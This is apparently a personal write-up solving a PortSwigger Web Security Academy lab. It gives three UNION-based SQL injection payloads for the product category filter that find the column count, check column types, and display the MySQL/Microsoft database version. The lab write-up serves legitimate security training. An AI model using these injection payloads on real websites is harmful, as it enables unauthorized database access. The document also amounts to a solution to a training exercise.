---
title: 'Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft'
tags: [Portswigger Web Security Academy, Web, Write Up, Web Security, OWASP, SQL Injection, Database Security]

category: "Security Practice｜Portswigger Web Security Academy｜SQL"
date: 2023-04-25
---

# Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft
<!-- more -->
###### tags: `Portswigger Web Security Academy` `Web`
* Description: his lab contains a SQL injection vulnerability in the product category filter. You can use a UNION attack to retrieve the results from an injected query.
* Goal: To solve the lab, display the database version string. 

## Exp
1. Consider # of column
    
    Payload: `?category=Accessories' union select NULL,NULL -- #`
2. Consider column type

    Payload: `?category=Accessories' union select 'a','a' -- #`
Both of them contained text.
3. Attack
    
    Payload: `?category=Accessories' union select 'abc',@@version -- #`

![](https://i.imgur.com/vOx5kCK.png)